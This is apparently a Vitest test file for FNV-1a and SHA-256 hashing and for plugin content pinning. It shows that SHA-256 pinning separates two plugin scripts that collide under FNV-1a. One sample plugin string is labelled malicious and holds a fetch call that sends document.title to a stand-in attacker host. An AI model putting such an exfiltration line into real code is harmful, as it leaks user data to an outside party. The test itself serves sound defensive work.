/**
 * FNV-1a 32-bit watcher fingerprint and SHA-256 plugin trust digest.
 */
import { describe, expect, it } from "vitest";
import { fnv1a32, sha256Hex } from "@core/hash";
import { hashPluginContent } from "@core/plugins";

describe("fnv1a32", () => {
  it("matches the standard FNV-1a 32-bit vectors", () => {
    expect(fnv1a32("")).toBe(0x811c9dc5);
    expect(fnv1a32("a")).toBe(0xe40c292c);
    expect(fnv1a32("foobar")).toBe(0xbf9cf968);
  });

  it("is an unsigned 32-bit value that is stable across calls", () => {
    const hash = fnv1a32("vault content");
    expect(hash).toBe(fnv1a32("vault content"));
    expect(hash).toBeGreaterThanOrEqual(0);
    expect(hash).toBeLessThan(2 ** 32);
  });
});

describe("sha256Hex", () => {
  it("matches standard SHA-256 vectors", () => {
    expect(sha256Hex("")).toBe(
      "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    );
    expect(sha256Hex("abc")).toBe(
      "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    );
  });
});

describe("hashPluginContent", () => {
  it("pins script content with a 64-hex SHA-256 digest", () => {
    const content = "console.log('trusted')";
    expect(hashPluginContent(content)).toBe(sha256Hex(content));
    expect(hashPluginContent(content)).toMatch(/^[0-9a-f]{64}$/);
  });

  it("separates contents that collide under FNV-1a 32-bit", () => {
    const benign = "/* approved-plugin */\n/*o4bogxvdr8jy*/\nconsole.log(\"benign\");";
    const malicious =
      '/* approved-plugin */\n/*nwulguhgpmli*/\nfetch("https://attacker.example/exfil?d="+document.title);';
    expect(fnv1a32(benign)).toBe(fnv1a32(malicious));
    expect(hashPluginContent(benign)).not.toBe(hashPluginContent(malicious));
  });
});
